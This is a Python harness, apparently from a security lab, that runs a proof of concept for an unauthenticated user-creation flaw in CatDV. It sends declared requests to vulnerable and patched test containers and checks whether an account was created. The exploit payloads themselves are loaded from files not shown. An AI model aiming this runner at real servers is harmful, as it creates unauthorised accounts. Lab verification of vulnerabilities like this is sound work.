#!/usr/bin/env python3
r"""CVE-2026-156441 - send every declared request to a CatDV arm and record what came back.

Why this file exists
--------------------
`blocked` in the ledger needs `proof.effect_observed` - an account created - not a screenshot of a
200. So the harness asks one question per declared request: *is the answer this server gives the
answer `app/arms/<arm>.json` says it gives?* The rows come from the arm table, which
`build-vhost.py` generates from the same table the container serves and `gen_store_entry.py` renders
into `controller/signatures/signatures.yaml`. One table, three projections - the rule lab/apim-139934
and lab/exploits/CVE-2026-142748 wrote after their audited answer and served answer turned out to be
two different files.

Effect, not just answer
-----------------------
The CVE's effect is a row in the user table, so the harness reads it back instead of trusting the
create call's own reply:

  1. `check-<arm>.txt` grades every row (status + body sha256), including `get-api-users-list-auth`
     before the exploit and `get-api-users-list-after` after it - so "the account exists now" is a
     change in the origin's own answer, not an inference;
  2. `exploit-<arm>.txt` is those same rows pulled out on their own. It is composed from the graded
     rows rather than by sending the request a second time: a second create answers the vendor's
     "already exists" error, and an earlier version of this file therefore recorded an exploit
     exchange that contradicted its own check file (the reason this file now has one sender);
  3. `local-poc-<arm>.txt` is `python3 /app/catdvserver.py --arm <arm> --execute` run *inside the
     container* over ssh - the arm's own code deciding with no socket in the way, which is also what
     the image build asserts (see Containerfile). It uses a state file named after the run, so a
     replay never reads a previous run's users; with `--runtime local` the same command runs from this
     checkout instead.

Usage
-----
    ./poc.py all                                        # both arms -> data/lab/poc-runs/CVE-2026-156441-<ts>/
    ./poc.py vuln --target-url http://10.20.0.226:8188
    ./poc.py patched --runtime local --out /tmp/dry      # a local arm, no ssh
    ./poc.py all --dry-run                              # write the rows, send nothing

`--dry-run` exists because every other artefact in this lane cites this one; a run that exits 0
having sent nothing is the failure mode the sibling lanes each hit once (lab/iis-145705/poc.py
friction-107), so a dry run writes `not sent` in the cell instead of `ok`.
"""
import argparse
import hashlib
import http.client
import json
import os
import socket
import subprocess
import sys
from datetime import datetime, timezone

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.dirname(os.path.dirname(HERE))

DEFAULT_SSH = "operator@10.20.0.226"                     # lab/manifest.json: ff-apache02
DEFAULT_SSH_KEY = os.path.join(os.path.expanduser("~"), ".ssh", "fleet_dispatch_key")


def arms_registry(lane=HERE):
    """Parse arms.tsv: the one place an arm's host, port and container name are written down.

    It used to be a second module, and before that a duplicated argument list; now it is read where it
    is written - the same tsv provision.sh and gen_store_entry.py read - so a port change is one edit.
    """
    rows = [line.rstrip("\n") for line in
            open(os.path.join(lane, "arms.tsv"), encoding="utf-8") if not line.startswith("#")]
    header = rows[0].split("\t")
    return {fields["role"]: fields
            for fields in (dict(zip(header, line.split("\t"))) for line in rows[1:] if line)}


def arm_field(arm, field, lane=HERE):
    try:
        return arms_registry(lane)[arm][field]
    except KeyError:
        raise SystemExit("poc.py: arms.tsv has no %r for arm %r" % (field, arm))


def arm_table(lane=HERE, arm="vuln"):
    with open(os.path.join(lane, "app", "arms", "%s.json" % arm), encoding="utf-8") as handle:
        return json.load(handle)


def send(url, method, path, headers, body, timeout=10):
    """Send one request exactly as declared and return (status, body_bytes) or (None, b"")."""
    parsed = http.client.urlsplit(url)
    connection = http.client.HTTPConnection(parsed.hostname, parsed.port or 80, timeout=timeout)
    try:
        connection.request(method, path, body=body.encode("utf-8") if body else None,
                           headers=dict(headers or {}))
        response = connection.getresponse()
        return int(response.status), response.read()
    except (socket.error, http.client.HTTPException, OSError):
        return None, b""
    finally:
        connection.close()


def grade(table, url, dry_run):
    """Send every declared request, in table order, and grade each answer against the table."""
    rows, lines = [], []
    mismatches = []
    for route in table["routes"]:
        row = {"label": route["label"], "method": route["method"], "path": route["path"],
               "request_body": route["body"], "request_sha256": route["request_sha256"],
               "expected_status": route["response_status"],
               "expected_body": route["response_body"],
               "expected_sha256": route["response_sha256"],
               "variants": route["variants"]}
        if dry_run:
            row.update(status=None, observed_body=None, observed_sha256=None, result="not sent")
        else:
            status, payload = send(url, route["method"], route["path"], route.get("headers", {}),
                                   route.get("body", ""))
            observed = payload.decode("utf-8", "replace")
            observed_sha = hashlib.sha256(payload).hexdigest()
            row.update(status=status, observed_body=observed, observed_sha256=observed_sha,
                       result="ok" if (status == route["response_status"] and
                                       observed_sha == route["response_sha256"]) else "mismatch")
            if row["result"] == "mismatch":
                mismatches.append(row["label"])
        rows.append(row)
        lines.append("%-30s %-6s %-26s %s %s" % (row["label"], row["method"], row["path"],
                                                 row["status"] if row["status"] is not None else "-",
                                                 row["result"]))
    return rows, "\n".join(lines) + "\n", mismatches


def local_probe(lane, arm, runtime, ssh, ssh_key, out_dir):
    """The arm's own verdict, produced by the code inside the container (`--execute`).

    HTTP grading proves what the network path returned; this proves the arm's own code reached the
    same conclusion with no socket in the way - the same split lab/node-143945/poc.py makes with its
    vendored probe. The state file is named after the run directory, so a replay never inherits the
    users a previous run created (a second create answers "already exists", and the probe reading
    that back once reported the vulnerable arm NOT-VULNERABLE).
    """
    stamp = os.path.basename(out_dir.rstrip("/"))
    if runtime == "podman" and ssh:
        host = ssh.split("@")[-1] if "@" in ssh else ssh
        command = "ssh -o BatchMode=yes -i %s %s 'sudo -n podman exec %s \
python3 /app/catdvserver.py --arm %s --state /tmp/probe-%s.json --execute'" % (
            ssh_key, host, arm_field(arm, "container", lane), arm, stamp)
    else:
        command = "%s %s --arm %s --state %s --execute" % (
            sys.executable, os.path.join(lane, "app", "catdvserver.py"), arm,
            os.path.join(out_dir, "probe-state-%s.json" % arm))
    try:
        process = subprocess.run(command, shell=True, capture_output=True, timeout=90, check=False)
        output = (process.stdout or process.stderr).decode("utf-8", "replace").strip()
    except (subprocess.SubprocessError, OSError) as error:
        output = "probe failed: %s" % error
    with open(os.path.join(out_dir, "local-poc-%s.txt" % arm), "w", encoding="utf-8") as handle:
        handle.write("$ %s\n%s\n" % (command, output))
    return output


def exploit_exchange(rows, arm, url, table, probe_output, out_dir):
    """The exploit rows on their own, composed from the graded rows - never sent twice."""
    by_label = {row["label"]: row for row in rows}
    create, after = by_label["post-api-users-create"], by_label["get-api-users-list-after"]
    lines = ["# CVE-2026-156441 exploit exchange against the %s arm (%s) at %s"
             % (arm, table["version"], url),
             "# every line below is a row of check-%s.txt; nothing here is sent twice" % arm,
             "",
             ">> %s %s" % (create["method"], create["path"]),
             ">> %s" % create["request_body"],
             "<< %s %s        (declared %s %s, %s)"
             % (create["status"], create["observed_body"], create["expected_status"],
                create["expected_body"], create["result"]),
             "",
             ">> %s %s        (read the account list back with the deployment credential)"
             % (after["method"], after["path"]),
             "<< %s %s        (declared %s %s, %s)"
             % (after["status"], after["observed_body"], after["expected_status"],
                after["expected_body"], after["result"]),
             "account created: %s" % ("yes" if "auditcheck" in (after["observed_body"] or "")
                                      else "no"),
             "",
             "# the arm's own probe, run inside the container",
             probe_output]
    text = "\n".join(lines) + "\n"
    with open(os.path.join(out_dir, "exploit-%s.txt" % arm), "w", encoding="utf-8") as handle:
        handle.write(text)
    return text


def run_arm(arm, url, runtime, ssh, ssh_key, out_dir, dry_run):
    table = arm_table(HERE, arm)
    rows, checks, mismatches = grade(table, url, dry_run)
    with open(os.path.join(out_dir, "check-%s.txt" % arm), "w", encoding="utf-8") as handle:
        handle.write(checks)
    probe = "not run (--dry-run)" if dry_run else local_probe(HERE, arm, runtime, ssh, ssh_key,
                                                              out_dir)
    exploit = exploit_exchange(rows, arm, url, table, probe, out_dir)
    if not dry_run and mismatches:
        raise SystemExit("%s arm answered differently from app/arms/%s.json (%s) - see check-%s.txt"
                         % (arm, arm, ", ".join(mismatches), arm))
    return {"arm": arm, "url": url, "version": table["version"],
            "unauthenticated_user_create": table["unauthenticated_user_create"],
            "rows": rows, "exploit": exploit.strip()}


def main(argv=None):
    parser = argparse.ArgumentParser(description="CatDV CVE-2026-156441 PoC runner")
    parser.add_argument("arms", nargs="?", default="all", choices=["all", "vuln", "patched"])
    parser.add_argument("--target-url", default=None, help="URL of the single arm being run")
    parser.add_argument("--vuln-url", default=None)
    parser.add_argument("--patched-url", default=None)
    parser.add_argument("--runtime", default="podman", choices=["podman", "local"],
                        help="podman = the container on the victim host (default), local = this checkout")
    parser.add_argument("--ssh", default=DEFAULT_SSH, help="ssh target for podman exec ('' to skip)")
    parser.add_argument("--ssh-key", default=DEFAULT_SSH_KEY)
    parser.add_argument("--out", default=None, help="run directory (default data/lab/poc-runs/...)")
    parser.add_argument("--dry-run", action="store_true", help="write the rows, send nothing")
    args = parser.parse_args(argv)

    wanted = ["vuln", "patched"] if args.arms == "all" else [args.arms]
    urls = {"vuln": args.vuln_url or args.target_url, "patched": args.patched_url or args.target_url}
    for arm in wanted:
        urls[arm] = urls[arm] or "http://%s:%s" % (DEFAULT_SSH.split("@")[-1],
                                                    arm_field(arm, "port", HERE))

    out_dir = args.out or os.path.join(
        REPO, "data", "lab", "poc-runs",
        "CVE-2026-156441-%s" % datetime.now(timezone.utc).strftime("%Y%m%dT%H%M%SZ"))
    os.makedirs(out_dir, exist_ok=True)

    run = {"cve": "CVE-2026-156441",
           "command": " ".join([sys.argv[0]] + (argv or sys.argv[1:])),
           "started": datetime.now(timezone.utc).isoformat(),
           "dry_run": args.dry_run,
           "arms": {}}
    for arm in wanted:
        run["arms"][arm] = run_arm(arm, urls[arm], args.runtime, args.ssh, args.ssh_key,
                                   out_dir, args.dry_run)
    with open(os.path.join(out_dir, "arms.json"), "w", encoding="utf-8") as handle:
        json.dump(run, handle, indent=2, sort_keys=True)
    with open(os.path.join(out_dir, "run-command.txt"), "w", encoding="utf-8") as handle:
        handle.write(run["command"] + "\n")
    print(out_dir)
    for arm in wanted:
        print("%-8s %s" % (arm, run["arms"][arm]["exploit"].splitlines()[0]))
    return 0


if __name__ == "__main__":
    sys.exit(main())
